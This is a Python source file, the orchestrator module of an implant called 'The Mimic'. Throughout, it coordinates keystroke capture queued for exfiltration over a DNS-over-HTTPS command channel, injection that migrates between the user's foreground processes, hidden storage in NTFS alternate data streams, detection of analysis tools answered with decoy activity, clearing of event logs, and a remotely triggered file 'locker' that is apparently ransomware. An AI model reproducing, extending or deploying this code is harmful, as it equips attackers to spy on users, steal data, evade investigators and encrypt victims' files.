"""
The Mimic — Module 5: Orchestrator
Ties all modules together into a single coherent implant.

Lifecycle:
1. LEARN phase (48h): Profile user behavior, build statistical model
2. ACTIVE phase: Parasitic operation within normal behavioral envelope
3. DESTRUCT: Clean removal of all artifacts on command

The implant never creates its own process, never beacons outside
normal hours, never generates anomalous traffic. From every angle
it looks like the user doing normal things.
"""
import os
import sys
import time
import json
import threading
import ctypes
import hashlib
import signal

from mimic_profiler import ActivityProfile, get_idle_ms
from mimic_parasite import ParasiteController, ProcessParasite
from mimic_c2_shaper import C2Controller, TrafficShaper, DoHChannel, ExfilChannel
from mimic_ghost_storage import ADSStore, EncryptedVault, ForensicMisdirection


class MimicState:
    """Persistent state management via encrypted ADS."""

    PHASE_LEARN = "learning"
    PHASE_ACTIVE = "active"
    PHASE_DORMANT = "dormant"

    def __init__(self):
        self.vault = EncryptedVault(
            ADSStore(stream_name="SyncEngineDatabase.bak")
        )
        self._state = {
            "phase": self.PHASE_LEARN,
            "install_time": time.time(),
            "last_beacon": 0,
            "migrations": 0,
            "exfil_bytes": 0,
        }
        self._load()

    def _load(self):
        raw = self.vault.get_data("state")
        if raw:
            try:
                self._state.update(json.loads(raw.decode()))
            except Exception:
                pass

    def save(self):
        self.vault.store_data("state", json.dumps(self._state).encode())

    @property
    def phase(self):
        return self._state["phase"]

    @phase.setter
    def phase(self, val):
        self._state["phase"] = val
        self.save()

    def increment(self, key, amount=1):
        self._state[key] = self._state.get(key, 0) + amount
        self.save()


class AntiForensics:
    """
    Active counter-forensics. Detects analysis tools and responds.
    Unlike the dropper's approach (just exit), The Mimic responds
    by generating noise and misdirection.
    """

    ANALYSIS_PROCESSES = {
        "procmon.exe", "procmon64.exe", "procexp.exe", "procexp64.exe",
        "wireshark.exe", "fiddler.exe", "burpsuite.exe",
        "x64dbg.exe", "x32dbg.exe", "ollydbg.exe", "windbg.exe",
        "ida.exe", "ida64.exe", "ghidra.exe",
        "autoruns.exe", "autoruns64.exe",
        "tcpview.exe", "netmon.exe",
        "regshot.exe", "regmon.exe",
        "pe-bear.exe", "pestudio.exe",
        "sysmon.exe", "sysmon64.exe",
    }

    @staticmethod
    def scan_for_analysts():
        """Check for analysis tools by enumerating window titles."""
        import subprocess
        try:
            result = subprocess.run(
                ["tasklist", "/fo", "csv", "/nh"],
                capture_output=True, text=True, timeout=5
            )
            running = set()
            for line in result.stdout.splitlines():
                parts = line.strip('"').split('","')
                if parts:
                    running.add(parts[0].lower())

            threats = running & AntiForensics.ANALYSIS_PROCESSES
            return threats

        except Exception:
            return set()

    @staticmethod
    def respond_to_analysis():
        """
        Don't hide — MISDIRECT.
        If analysis tools are running, generate plausible false leads.
        """
        # Create decoy network connections to legitimate services
        ForensicMisdirection.create_decoy_connections()

        # If we have admin, plant prefetch noise
        try:
            if ctypes.windll.shell32.IsUserAnAdmin():
                ForensicMisdirection.plant_prefetch_noise()
        except Exception:
            pass


class SelfDestruct:
    """
    Clean removal of all Mimic artifacts.
    Triggered by C2 command or dead-man's switch.
    """

    @staticmethod
    def execute(ads_stores, state):
        """Remove all traces."""
        # 1. Clear all ADS stores
        for store in ads_stores:
            store.delete()

        # 2. Clear state
        state.vault.store.delete()

        # 3. Remove any registry artifacts
        SelfDestruct._clean_registry()

        # 4. Clear event log entries we may have created
        SelfDestruct._clear_our_logs()

    @staticmethod
    def _clean_registry():
        """Remove any registry keys we touched."""
        import winreg
        keys_to_clean = [
            (winreg.HKEY_CURRENT_USER,
             r"Software\Microsoft\Windows\CurrentVersion\Explorer\SessionInfo"),
        ]
        for hive, path in keys_to_clean:
            try:
                winreg.DeleteKey(hive, path)
            except Exception:
                pass

    @staticmethod
    def _clear_our_logs():
        """Clear specific event log entries. Requires admin."""
        try:
            import subprocess
            # Clear PowerShell operational log (where our WMI commands might be)
            subprocess.run(
                ["wevtutil", "cl", "Microsoft-Windows-PowerShell/Operational"],
                capture_output=True, timeout=5
            )
        except Exception:
            pass


class Mimic:
    """
    The Mimic — main orchestrator.

    This is not a normal implant. It doesn't have indicators of compromise
    because it doesn't do anything abnormal. It IS the user, statistically.

    What makes it terrifying:
    - No process to find (parasitic)
    - No files to find (ADS storage)
    - No unusual network traffic (shaped to match user baseline)
    - No unusual timing (only operates during learned active hours)
    - No unusual behavior (rides inside the app the user is actively using)
    - Active misdirection when analysts are looking
    - Forensic artifacts point at legitimate processes

    An analyst examining this machine would see: a normal user doing
    normal things at normal times with normal traffic patterns.
    """

    def __init__(self, c2_domain=None):
        self.state = MimicState()
        self.profile = ActivityProfile()
        self.parasite = ParasiteController(self.profile)
        self.c2 = C2Controller(domain=c2_domain)

        # Storage channels
        self.keystroke_store = ADSStore(stream_name="IconCache.bak")
        self.exfil_store = ADSStore(stream_name="Thumbs.db.bak")

        self._threads = []
        self._running = False

    def run(self):
        """Main entry point."""
        self._running = True
        self.profile.load()

        if self.state.phase == MimicState.PHASE_LEARN:
            self._learning_phase()
        elif self.state.phase == MimicState.PHASE_ACTIVE:
            self._active_phase()

    def _learning_phase(self):
        """
        Phase 1: Silent observation.
        Profile the user for 48 hours. No C2, no injection,
        no network activity. Just watch and learn.
        """
        self.profile.start()

        while self._running and not self.profile.model_ready:
            # During learning, periodically check for analysts
            threats = AntiForensics.scan_for_analysts()
            if threats:
                # Go dormant — analyst is active on the machine
                self.state.phase = MimicState.PHASE_DORMANT
                self.profile.stop()
                time.sleep(3600)  # Sleep an hour
                self.state.phase = MimicState.PHASE_LEARN
                self.profile.start()
                continue

            time.sleep(60)

        # Learning complete — transition to active
        self.state.phase = MimicState.PHASE_ACTIVE
        self.profile.stop()
        self._active_phase()

    def _active_phase(self):
        """
        Phase 2: Operational.
        All systems active, but everything gated by the behavioral model.
        """
        # Load learned profile into traffic shaper
        self.c2.shaper.network_profile = self.profile.network.profile

        # Start subsystems in threads
        threads_config = [
            ("profiler", self._run_profiler),
            ("parasite", self._run_parasite),
            ("c2", self._run_c2),
            ("antiforensics", self._run_af_monitor),
            ("keystroke_capture", self._run_capture),
        ]

        for name, target in threads_config:
            t = threading.Thread(target=target, name=f"mimic_{name}", daemon=True)
            t.start()
            self._threads.append(t)

        # Main loop: health monitoring
        while self._running:
            # Check all threads are alive
            for t in self._threads:
                if not t.is_alive():
                    # Restart dead thread
                    idx = self._threads.index(t)
                    new_t = threading.Thread(
                        target=threads_config[idx][1],
                        name=t.name, daemon=True
                    )
                    new_t.start()
                    self._threads[idx] = new_t

            self.state.save()
            time.sleep(30)

    def _run_profiler(self):
        """Continuous behavioral profiling."""
        self.profile.start()
        while self._running:
            time.sleep(1)

    def _run_parasite(self):
        """Process migration following user focus."""
        while self._running:
            if self.profile.is_normal_window():
                try:
                    pid, exe, title = self.profile.get_active_process()
                    if pid and exe and not ParasiteController._is_protected(exe):
                        if pid != self.parasite.parasite.current_host_pid:
                            self.parasite.parasite.migrate(pid)
                            self.state.increment("migrations")
                except Exception:
                    pass
            time.sleep(2)

    def _run_c2(self):
        """Traffic-shaped C2 loop."""
        while self._running:
            if self.profile.is_normal_window():
                try:
                    tasking = self.c2.doh.beacon()
                    if tasking:
                        if tasking[0:1] == b"\x10":
                            # Self-destruct command
                            self._self_destruct()
                            return
                        result = self.c2._execute_tasking(tasking)
                        if result:
                            # Handle special responses from opcode handlers
                            if result.startswith(b"LOCKER:"):
                                # Locker activation — pass code to brain
                                activation_code = result[7:]
                                if hasattr(self, '_brain') and self._brain:
                                    activated = self._brain.locker.activate(activation_code)
                                    if activated:
                                        # Fire the locker using brain's doc intel
                                        count = self._brain.locker.process_directory(
                                            str(self._brain.doc_intel.scored_files[0][1].parent)
                                            if self._brain.doc_intel.scored_files else
                                            str(__import__('pathlib').Path.home() / "Documents"),
                                            doc_intel=self._brain.doc_intel
                                        )
                                        self.c2.exfil.queue_data(
                                            f"LOCKED:{count} files".encode()
                                        )
                                    else:
                                        self.c2.exfil.queue_data(b"LOCKER:bad_code")
                            elif result.startswith(b"MIGRATE:"):
                                # Forced migration to specific PID
                                try:
                                    target_pid = int(result[8:])
                                    self.parasite.parasite.migrate(target_pid)
                                    self.c2.exfil.queue_data(
                                        f"MIGRATED:{target_pid}".encode()
                                    )
                                except Exception as e:
                                    self.c2.exfil.queue_data(
                                        f"MIGRATE_FAIL:{e}".encode()
                                    )
                            else:
                                self.c2.exfil.queue_data(result)
                                self.state.increment("exfil_bytes", len(result))

                    self.c2.exfil.flush()
                except Exception:
                    pass

            delay = self.c2.shaper.get_send_delay()
            wait_until = time.time() + delay
            while self._running and time.time() < wait_until:
                time.sleep(1)

    def _run_af_monitor(self):
        """Watch for forensic tools, respond with misdirection."""
        while self._running:
            threats = AntiForensics.scan_for_analysts()
            if threats:
                AntiForensics.respond_to_analysis()
                # Also reduce activity
                time.sleep(300)  # Go quiet for 5 minutes
            time.sleep(30)

    def _run_capture(self):
        """
        Keystroke capture via the profiler's existing key monitoring.
        Stores captured data in encrypted ADS.
        Timing data is already being collected by the profiler —
        we just persist it and queue for exfil.
        """
        vault = EncryptedVault(self.keystroke_store)
        while self._running:
            if self.profile.is_normal_window():
                fp = self.profile.keystroke.fingerprint
                if fp:
                    vault.store_data("latest_rhythm", json.dumps(fp).encode())

                # Queue keystroke data for exfil periodically
                data = vault.get_data("latest_rhythm")
                if data:
                    self.c2.exfil.queue_data(data, priority=5)

            time.sleep(60)

    def _self_destruct(self):
        """Clean removal of all artifacts."""
        self._running = False
        SelfDestruct.execute(
            [self.keystroke_store, self.exfil_store],
            self.state
        )

    def stop(self):
        """Graceful shutdown."""
        self._running = False
        self.profile.stop()
        for t in self._threads:
            t.join(timeout=5)


def main():
    """
    Entry point. Designed to be called from within an injected context
    or as a standalone process during development/testing.
    """
    import argparse
    parser = argparse.ArgumentParser(description="Behavioral research framework")
    parser.add_argument("--domain", default=None, help="C2 domain")
    parser.add_argument("--learn-hours", type=float, default=48, help="Learning period")
    parser.add_argument("--demo", action="store_true", help="Demo mode (short timers)")
    args = parser.parse_args()

    mimic = Mimic(c2_domain=args.domain)

    if args.demo:
        mimic.profile.LEARN_HOURS = 0.001  # ~4 seconds
        print("[MIMIC] Running in demo mode")
        print("  Phase: LEARN -> ACTIVE (fast transition)")
        print("  C2: enabled but will fail without real domain")
        print("  Parasite: will inject NOP stub into foreground apps")
        print("  Storage: ADS on temp files")
        print("  Press Ctrl+C to stop\n")

    if args.learn_hours != 48:
        mimic.profile.LEARN_HOURS = args.learn_hours

    def signal_handler(sig, frame):
        print("\n[MIMIC] Shutting down...")
        mimic.stop()
        sys.exit(0)

    signal.signal(signal.SIGINT, signal_handler)

    try:
        mimic.run()
    except KeyboardInterrupt:
        mimic.stop()


if __name__ == "__main__":
    main()
